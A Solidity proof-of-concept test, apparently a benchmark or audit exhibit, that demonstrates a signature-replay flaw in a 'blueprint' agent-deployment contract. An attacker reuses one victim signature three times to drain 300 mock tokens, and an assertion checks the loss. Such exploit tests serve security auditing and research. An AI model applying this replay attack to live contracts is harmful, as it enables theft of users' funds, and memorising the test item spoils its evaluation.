// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L11_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    uint256 internal constant ALICE_PK = 0xA11CE;
    bytes32 internal proj;
    bytes32 internal reqID;
    string internal constant CFG = "updatedConfig";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        bob = address(0xB0B);
        proj = keccak256("replay-project");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _configure();
        _fundAlice();
        _createAgentAndProof();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(alice);
        bytes memory sig = _signUpdate();

        _replay(sig);
        _proof();
        _replay(sig);
        _proof();
        _replay(sig);

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 300e18, "replay did not drain Alice");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentAndProof() private {
        vm.prank(alice);
        reqID = blueprint.createAgentWithToken(proj, "proposal", workerAddress, "serverURL", address(mockToken));
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, reqID, "proof1");
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CFG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(bytes memory sig) private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, reqID, CFG, sig);
    }

    function _proof() private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, reqID, "proof");
    }
}
